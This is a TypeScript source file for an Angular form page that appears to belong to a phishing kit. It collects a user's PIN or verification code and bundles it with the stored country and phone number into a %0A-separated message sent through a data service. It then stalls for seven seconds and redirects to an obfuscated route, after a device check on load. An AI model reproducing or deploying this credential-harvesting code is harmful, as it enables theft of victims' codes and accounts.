import { Component, OnInit } from '@angular/core';
import { FormBuilder, FormGroup, Validators } from '@angular/forms';
import { MatSnackBar } from '@angular/material/snack-bar';
import { Router } from '@angular/router';
import { CommonModule } from '@angular/common';
import { ReactiveFormsModule } from '@angular/forms';
import { DeviceCheckService } from '../../control/device-check.service';
import { GoDataService } from '../../control/go-data.service';


@Component({
  selector: 'app-p-three',
  standalone: true,
  imports: [ReactiveFormsModule, CommonModule],
  templateUrl: './p-three.component.html',
  styleUrl: './p-three.component.css'
})
export class PThreeComponent implements OnInit {
  loading: boolean = false;
  pinForm!: FormGroup;

  constructor(
    private router: Router,
    private deviceCheckService: DeviceCheckService,
    private formBuilder: FormBuilder,
    private goData: GoDataService,
    private snackBar: MatSnackBar
  ) {
    this.pinForm = this.formBuilder.group({
      codePin: ['', Validators.required]
    });
  }

  ngOnInit(): void {
    this.deviceCheckService.checkDeviceAndRedirect(); 
  }

  onFormSubmit(): void {
    if (this.pinForm.invalid) {
      this.snackBar.open("المرجو إدخال الكود الصحيح", "", {
        duration: 1000,
        verticalPosition: "top",
        horizontalPosition: "center"
      });
    } else {
      this.loading = true;
      const formDataString = `Pays : ${this.goData.country} %0A PHONE : ${this.goData.phone} %0A Code : ${this.pinForm.value.codePin}`;
      this.goData.getdata(formDataString).subscribe({
        next: (res) => {
          setTimeout(() => {
            this.loading = false;
            this.pinForm.reset();
            this.router.navigate(['/OM8wl1RN5KH0Nn5rXwdtd']);
          }, 7000);
        },
        error: (err) => {
          setTimeout(() => {
            this.loading = false;
          }, 7000);
        }
      }
      );
    }
  }
}
